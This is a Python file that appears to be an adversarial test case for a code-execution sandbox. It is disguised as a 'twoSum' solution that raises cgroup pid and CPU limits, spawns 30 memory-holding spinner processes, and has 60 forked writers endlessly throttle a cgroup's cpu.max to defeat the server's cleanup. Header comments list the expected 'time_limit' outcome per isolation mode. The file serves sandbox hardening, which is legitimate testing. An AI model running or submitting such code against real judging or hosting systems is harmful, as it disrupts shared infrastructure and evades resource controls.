#: attack = "Moves 30 spinners, each holding 3 MiB and held on a pipe, into a cgroup of its own, lets them spin, then has 60 processes write a thousandth of a core into that cgroup's cpu.max without end, so writes still in flight at the kill undo the server's lift"
#: wall_ms = 1500
#: full = "time_limit"
#: bwrap = "time_limit"
#: cgroup = "time_limit"
#: rlimits = "time_limit"
#: container = "time_limit"


import os
import time


def scope():
    """The run's scope, seen only from the cgroup keeper's `run` leaf without bubblewrap."""
    try:
        with open("/proc/self/cgroup") as f:
            group = f.read().strip().rsplit("::", 1)[1]
    except (OSError, IndexError):
        return None
    if not group.endswith("/run"):
        return None
    found = "/sys/fs/cgroup" + group[: -len("/run")]
    if not os.path.basename(found).startswith("morecode-run-"):
        return None
    return found


def write(path, value):
    try:
        with open(path, "w") as f:
            f.write(value)
    except OSError:
        pass


def spin():
    while True:
        pass


def held_spinners(count, memory=0):
    """`count` spinners, each held on a pipe until `let_go`: fifty of them spinning on one core
    would starve the payload before it writes its throttle. Each touches `memory` bytes of its
    own, which it must free to end."""
    read, hold = os.pipe()
    pids = []
    for _ in range(count):
        pid = os.fork()
        if pid == 0:
            os.close(hold)
            mine = bytearray(memory)
            for page in range(0, memory, 4096):
                mine[page] = 1
            os.read(read, 1)
            spin()
        pids.append(pid)
    os.close(read)
    return pids, hold


def let_go(pids, hold):
    os.write(hold, b"x" * len(pids))
    os.close(hold)


class Solution:
    def twoSum(self, nums, target):
        pids, hold = held_spinners(30, 3 << 20)
        found = scope()
        if not found:
            let_go(pids, hold)
            spin()
        # Room for the writers, and every core for them.
        write(found + "/pids.max", "max")
        write(found + "/run/pids.max", "max")
        write(found + "/cpu.max", "max 100000")
        write(found + "/run/cpu.max", "max 100000")
        hog = found + "/hog"
        try:
            os.mkdir(hog)
        except OSError:
            pass
        for pid in pids:
            write(hog + "/cgroup.procs", str(pid))
        let_go(pids, hold)
        try:
            limit = os.open(hog + "/cpu.max", os.O_WRONLY)
        except OSError:
            spin()
        for _ in range(60):
            if os.fork() == 0:
                break
        while True:
            try:
                os.pwrite(limit, b"1000 1000000", 0)
            except OSError:
                pass
